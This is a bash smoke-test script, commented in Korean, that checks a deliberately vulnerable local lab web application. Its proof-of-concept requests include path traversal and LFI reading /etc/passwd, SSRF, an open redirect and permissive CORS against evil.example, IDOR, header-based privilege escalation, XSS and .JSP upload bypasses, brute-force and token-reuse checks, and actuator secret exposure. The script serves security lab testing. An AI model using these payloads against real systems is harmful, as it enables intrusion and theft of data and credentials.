#!/usr/bin/env bash
# lab 프로필 + 전부 ON 상태에서 정상 기능과 취약 PoC를 확인한다. 실패해도 끝까지 돌고 마지막에 요약한다.
B=http://127.0.0.1:8080/api
FAILS=0; RESULTS=()
ok(){ RESULTS+=("PASS  $1"); }
ng(){ RESULTS+=("FAIL  $1 :: $2"); FAILS=$((FAILS+1)); }
chk(){ # name expected actual [detail]
  if [ "$2" = "$3" ]; then ok "$1"; else ng "$1" "expected=$2 actual=$3 ${4:-}"; fi; }
has(){ # name haystack needle
  if printf '%s' "$2" | grep -q -- "$3"; then ok "$1"; else ng "$1" "missing '$3' in: $(printf '%s' "$2" | head -c 200)"; fi; }
hasnot(){ if printf '%s' "$2" | grep -q -- "$3"; then ng "$1" "unexpected '$3' in: $(printf '%s' "$2" | head -c 200)"; else ok "$1"; fi; }
code(){ curl -s -o /tmp/body -w '%{http_code}' "$@"; }
body(){ cat /tmp/body; }
J='Content-Type: application/json'

# ---------- 가입 / 로그인 ----------
c=$(code -X POST $B/auth/signup -H "$J" -d '{"email":"lead@lab.test","password":"Lead-Pass1!","name":"팀장","rankLevel":2,"signupKey":"ci-signup-key"}')
chk "[정상] 팀장 가입(올바른 키) 201" 201 "$c" "$(body)"
c=$(code -X POST $B/auth/signup -H "$J" -d '{"email":"lead2@lab.test","password":"Lead-Pass1!","name":"팀장2","rankLevel":2,"signupKey":"WRONG"}')
chk "[4-5 ON] 가입 키 틀려도 팀장 가입 201" 201 "$c" "$(body)"
c=$(code -X POST $B/auth/signup -H "$J" -d '{"email":"emp@lab.test","password":"1234","name":"사원","rankLevel":1}')
chk "[3-1 ON] 비밀번호 1234 가입 201" 201 "$c" "$(body)"
c=$(code -X POST $B/auth/login -H "$J" -d '{"email":"nobody@lab.test","password":"x"}')
chk "[6-2 ON] 미가입 로그인 404" 404 "$c" "$(body)"

curl -s -D /tmp/h -o /tmp/body -X POST $B/auth/login -H "$J" -d '{"email":"lead@lab.test","password":"Lead-Pass1!"}'
LEAD=$(jq -r .data.accessToken /tmp/body); LEAD_RT=$(jq -r '.data.refreshToken // empty' /tmp/body)
LEAD_COOKIE=$(grep -i '^set-cookie:' /tmp/h | head -1)
[ -n "$LEAD" ] && [ "$LEAD" != null ] && ok "[정상] 팀장 로그인" || ng "[정상] 팀장 로그인" "$(body)"
[ -n "$LEAD_RT" ] && ok "[5-2 ON] 로그인 본문에 refreshToken" || ng "[5-2 ON] 로그인 본문에 refreshToken" "$(body | head -c 200)"
hasnot "[4-1 ON] Refresh 쿠키 HttpOnly 없음" "$LEAD_COOKIE" "HttpOnly"
has "[1-1 ON] Refresh 쿠키 SameSite=None" "$LEAD_COOKIE" "SameSite=None"
has "[7-3 ON] Server 헤더 FAKE-LAB" "$(cat /tmp/h)" "FAKE-LAB"
has "[7-3 ON] X-Powered-By" "$(cat /tmp/h)" "X-Powered-By"
hasnot "[4-3 ON] Cache-Control no-store 제거" "$(grep -i '^cache-control' /tmp/h)" "no-store"
LEADH="Authorization: Bearer $LEAD"

curl -s -D /tmp/h2 -o /tmp/body -X POST $B/auth/login -H "$J" -d '{"email":"emp@lab.test","password":"1234"}'
EMP=$(jq -r .data.accessToken /tmp/body); EMPH="Authorization: Bearer $EMP"
EMP_COOKIE=$(grep -i '^set-cookie:' /tmp/h2 | head -1 | sed 's/^[Ss]et-[Cc]ookie: *//; s/;.*//')
[ -n "$EMP" ] && [ "$EMP" != null ] && ok "[정상] 사원 로그인" || ng "[정상] 사원 로그인" "$(body)"

c=$(code $B/users/me -H "$LEADH"); chk "[정상] /users/me 200" 200 "$c"
has "[5-2 ON] /users/me 에 passwordHash" "$(body)" "passwordHash"
c=$(code "$B/users/lookup?email=lab.test" -H "$LEADH"); chk "[3-3 ON] 부분 검색 200" 200 "$c" "$(body)"
has "[3-3 ON] 부분 검색이 여러 계정 반환" "$(body)" "lead2@lab.test"

# ---------- 문서 / 버전 (정상 기능) ----------
c=$(code -X POST $B/documents -H "$LEADH" -H "$J" -d '{"name":"스모크 문서","description":"lab","inviteeEmails":["emp@lab.test"]}')
chk "[4-3 ON 영향] 팀장이 X-User-Rank 없이 문서 생성 → 403 (헤더 신뢰)" 403 "$c" "$(body)"
c=$(code -X POST $B/documents -H "$LEADH" -H "$J" -H "X-User-Rank: 2" -d '{"name":"스모크 문서","description":"lab","inviteeEmails":["emp@lab.test"]}')
chk "[정상] 팀장 문서 생성(+초대) 201" 201 "$c" "$(body)"; DOC1=$(jq -r .data.documentId /tmp/body)
c=$(code -X POST $B/documents -H "$EMPH" -H "$J" -H "X-User-Rank: 2" -d '{"name":"사원이 만든 문서","description":"4-3"}')
chk "[4-3 ON] 사원이 X-User-Rank:2 로 문서 생성 201" 201 "$c" "$(body)"; DOC_EMP=$(jq -r .data.documentId /tmp/body)
c=$(code -X POST $B/documents -H "$LEADH" -H "$J" -H "X-User-Rank: 2" -d '{"name":"비공개 문서","description":"초대 없음"}')
chk "[정상] 두 번째 문서 생성 201" 201 "$c"; DOC2=$(jq -r .data.documentId /tmp/body)

printf 'FAKE-LAB 스모크 본문 v1\n' > /tmp/v1.txt
c=$(code -X POST $B/documents/$DOC1/versions -H "$LEADH" -F "files=@/tmp/v1.txt"); chk "[정상] txt 버전 업로드 201" 201 "$c" "$(body)"
c=$(code -X POST $B/documents/$DOC2/versions -H "$LEADH" -F "files=@/tmp/v1.txt"); chk "[정상] 비공개 문서 버전 업로드 201" 201 "$c" "$(body)"
printf '<script>alert("FAKE-LAB xss")</script>\n' > /tmp/evil.html
c=$(code -X POST $B/documents/$DOC1/versions -H "$LEADH" -F "files=@/tmp/evil.html"); chk "[2-1 ON] .html 업로드 허용 201" 201 "$c" "$(body)"
printf 'dummy\n' > /tmp/shell.JSP
c=$(code -X POST $B/documents/$DOC1/versions -H "$LEADH" -F "files=@/tmp/shell.JSP"); chk "[2-1 ON] 대문자 .JSP 블랙리스트 우회 201" 201 "$c" "$(body)"
sleep 2
c=$(code $B/documents -H "$LEADH"); chk "[정상] 문서 목록 200" 200 "$c"; has "[정상] 목록에 문서" "$(body)" "스모크 문서"
c=$(code $B/documents/$DOC1 -H "$LEADH"); chk "[정상] 문서 단건 200" 200 "$c"
c=$(code $B/documents/$DOC1/versions -H "$LEADH"); chk "[정상] 버전 목록 200" 200 "$c"
c=$(code $B/documents/$DOC1/versions/1/content -H "$LEADH"); chk "[정상] 원문 보기 200" 200 "$c"; has "[정상] 원문 내용" "$(body)" "스모크 본문"
c=$(code $B/documents/$DOC1/history -H "$LEADH"); chk "[정상] 변천사 200" 200 "$c" "$(body | head -c 200)"
c=$(code $B/documents/$DOC1/versions/1/download -H "$LEADH"); chk "[정상] 원본 다운로드 200" 200 "$c"
c=$(code $B/help -H "$LEADH"); chk "[정상] 도움말 200" 200 "$c"
c=$(code "$B/documents?labSort=name" -H "$LEADH"); chk "[1-2 ON] labSort 샘플 조회 200" 200 "$c" "$(body)"; has "[1-2 ON] 샘플 행" "$(body)" "sample-alpha"
c=$(code "$B/documents?labSort=no_such_column" -H "$LEADH"); chk "[6-1 ON] 잘못된 ORDER BY → 500" 500 "$c" "$(body | head -c 200)"
has "[6-1 ON] 500 본문에 예외 상세" "$(body)" "Exception"

# 초대 수락 (정상) + 1-3
c=$(code $B/invitations -H "$EMPH"); chk "[정상] 사원 초대 목록 200" 200 "$c"; INV=$(jq -r '.data[0].invitationId // empty' /tmp/body)
if [ -n "$INV" ]; then c=$(code -X POST $B/invitations/$INV/accept -H "$EMPH"); chk "[정상] 초대 수락 200" 200 "$c" "$(body)"; else ng "[정상] 초대 수락" "초대 없음: $(body)"; fi
c=$(code $B/documents/$DOC1/versions/1/content -H "$EMPH"); chk "[정상] 초대받은 문서 원문 200" 200 "$c"
c=$(code $B/documents/$DOC2/versions/1/content -H "$EMPH"); chk "[1-3 ON] 초대 안 받은 문서 원문 200 (IDOR)" 200 "$c" "$(body | head -c 150)"
c=$(code $B/documents/$DOC2/versions/1/content-open); chk "[4-4 ON] 비인증 content-open 200" 200 "$c" "$(body | head -c 150)"

# ---------- 신규 분기 PoC ----------
c=$(code "$B/documents/$DOC1/versions/1/download?file=../../../../etc/passwd" -H "$EMPH"); chk "[2-2 ON] ?file=../etc/passwd 200" 200 "$c"; has "[2-2 ON] passwd 내용" "$(body)" "root:"
c=$(code "$B/help?page=../../../../etc/passwd" -H "$EMPH"); chk "[1-4 ON] help LFI 200" 200 "$c"; has "[1-4 ON] LFI 내용" "$(body)" "root:"
c=$(code -X POST $B/documents/$DOC1/versions/from-url -H "$LEADH" -H "$J" -d '{"url":"http://127.0.0.1:8080/api/actuator/health"}')
chk "[1-4 ON] SSRF localhost 가져오기 201" 201 "$c" "$(body | head -c 200)"
c=$(code "$B/auth/go?to=https://evil.example/login"); chk "[1-5 ON] 비인증 /auth/go 302" 302 "$c" "$(body)"
curl -s -D /tmp/h3 -o /dev/null -X OPTIONS $B/auth/refresh -H "Origin: https://evil.example" -H "Access-Control-Request-Method: POST"
has "[1-5 ON] CORS 임의 Origin 허용" "$(cat /tmp/h3)" "evil.example"
has "[1-5 ON] CORS credentials true" "$(cat /tmp/h3)" "Access-Control-Allow-Credentials: true"
c=$(code $B/admin/documents -H "$EMPH"); chk "[3-4 ON] 사원 /admin/documents 200" 200 "$c" "$(body | head -c 150)"; has "[3-4 ON] 전체 문서 노출" "$(body)" "비공개 문서"
c=$(code $B/management/documents -H "$EMPH"); chk "[정상] 사원 /management/documents 403" 403 "$c"
c=$(code $B/management/documents -H "$LEADH"); chk "[정상] 팀장 /management/documents 200" 200 "$c"
c=$(code -X POST $B/chat/sessions -H "$EMPH"); chk "[정상] 채팅 세션 생성 201" 201 "$c" "$(body)"; SID=$(jq -r .data.sessionId /tmp/body 2>/dev/null)
c=$(curl -s -o /tmp/body -w '%{http_code}' --max-time 30 -X POST $B/ai/chat -H "$EMPH" -H "$J" -d "{\"sessionId\":$SID,\"question\":\"스모크 질문\"}")
case "$c" in 200|502) ok "[8-1 ON] chat 경로 정상 종료 (code=$c, scope 확장 쿼리 통과)";; *) ng "[8-1 ON] chat" "code=$c $(body | head -c 200)";; esac

# ---------- 인증 계열 ----------
for i in 1 2 3 4 5 6 7; do curl -s -o /dev/null -X POST $B/auth/login -H "$J" -d '{"email":"emp@lab.test","password":"wrong"}'; done
c=$(code -X POST $B/auth/login -H "$J" -d '{"email":"emp@lab.test","password":"1234"}'); chk "[3-2 ON] 7회 실패 후에도 로그인 200" 200 "$c" "$(body | head -c 150)"
c=$(code -X POST $B/auth/logout -H "$EMPH" -H "Cookie: $EMP_COOKIE"); chk "[정상] 로그아웃 200" 200 "$c" "$(body)"
c=$(code -X POST $B/auth/refresh -H "Cookie: $EMP_COOKIE"); chk "[4-2 ON] 로그아웃한 쿠키로 재발급 200" 200 "$c" "$(body | head -c 150)"
c=$(code -X POST $B/auth/refresh -H "Cookie: $EMP_COOKIE"); chk "[4-2 ON] 같은 토큰 재사용 200 (회전 없음)" 200 "$c"

# ---------- 서버 설정 ----------
c=$(code -X TRACE $B/actuator/health); chk "[7-1 ON] TRACE 허용(405 아님)" 200 "$c"
c=$(code $B/actuator/env -H "$LEADH"); chk "[7-4 ON] actuator/env 200" 200 "$c" "$(body | head -c 100)"; has "[7-4 ON] env 값 노출" "$(body)" "ci-jwt-secret"

# ---------- 정리 (정상 삭제 기능) ----------
c=$(code -X DELETE $B/documents/$DOC_EMP -H "$EMPH"); chk "[정상] 사원이 자기 문서 삭제 204" 204 "$c" "$(body)"
c=$(code -X DELETE $B/documents/$DOC1 -H "$EMPH"); chk "[4-5 ON] 사원(열람자)이 팀장 문서 삭제 204" 204 "$c" "$(body)"

echo; echo "================ RESULT ================"
printf '%s\n' "${RESULTS[@]}"
echo "failures: $FAILS"
[ "$FAILS" -eq 0 ]
